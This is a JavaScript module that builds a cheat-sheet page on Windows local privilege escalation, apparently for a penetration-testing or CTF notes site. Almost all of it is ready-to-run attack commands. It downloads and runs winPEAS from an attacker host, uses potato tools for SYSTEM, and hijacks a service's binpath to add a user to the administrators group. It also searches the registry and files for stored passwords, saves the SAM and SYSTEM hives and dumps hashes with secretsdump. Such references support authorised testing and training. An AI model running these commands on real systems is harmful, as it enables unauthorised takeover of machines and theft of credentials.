import { h2, h3, h4, p, cmd, code, note } from '../../lib.mjs';

export default {
  slug: 'windows/windows_local_privilege_escalation',
  title: 'Windows Privilege Escalation',
  eyebrow: 'whoami /priv',
  lead: 'From a user shell to SYSTEM. Check privileges and services first, then tokens, unquoted paths and stored credentials.',
  body: [
    h2('First look'),
    cmd('whoami /all', { note: 'groups + privileges + SID' }),
    cmd('systeminfo', { note: 'OS build → patch level' }),
    cmd('net user; net localgroup administrators'),

    h2('Automated enumeration'),
    cmd('iwr http://$local_ip:$local_port/winPEASx64.exe -OutFile wp.exe; .\\wp.exe'),
    cmd('.\\PrivescCheck.ps1', { note: 'PowerShell alternative' }),
    note('`PowerUp.ps1` (`Invoke-AllChecks`) is a lighter PowerShell option when you can’t drop an EXE.'),

    h2('Token privileges'),
    cmd('whoami /priv'),
    p('`SeImpersonatePrivilege` or `SeAssignPrimaryToken` (common on service accounts / IIS) → a potato for SYSTEM:'),
    cmd('.\\GodPotato.exe -cmd "cmd /c whoami"'),
    note('Pick by Windows version: JuicyPotatoNG / PrintSpoofer / GodPotato. `SeBackupPrivilege` → read SAM/SYSTEM hives; `SeRestore`/`SeTakeOwnership` → overwrite protected files.'),

    h2('Services'),
    h4('Unquoted service path'),
    cmd('wmic service get name,pathname,startmode | findstr /i /v "C:\\Windows" | findstr /i /v """'),
    h4('Weak service permissions'),
    cmd('.\\accesschk64.exe -uwcqv "Users" *', { note: 'services users can modify' }),
    p('If you can reconfigure a service, repoint its binary and restart it:'),
    code('sc config <svc> binpath= "cmd /c net localgroup administrators <user> /add"\nsc stop <svc> & sc start <svc>', 'bash'),

    h2('Stored credentials'),
    cmd('reg query HKLM /f password /t REG_SZ /s'),
    cmd('cmdkey /list'),
    cmd('findstr /si password *.xml *.ini *.txt *.config 2>nul'),
    p('AlwaysInstallElevated (MSI as SYSTEM) — both keys = 1 is exploitable:'),
    cmd('reg query HKCU\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated'),
    cmd('reg query HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated'),

    h2('Dump hashes (as admin/SYSTEM)'),
    cmd('reg save HKLM\\SAM sam.save & reg save HKLM\\SYSTEM system.save'),
    cmd('secretsdump.py -sam sam.save -system system.save LOCAL', { note: 'run on your box' }),

    h2('Kernel / known exploits'),
    cmd('wes.py systeminfo.txt', { note: 'Windows Exploit Suggester vs systeminfo' }),
    cmd('searchsploit windows <build>'),
  ],
};
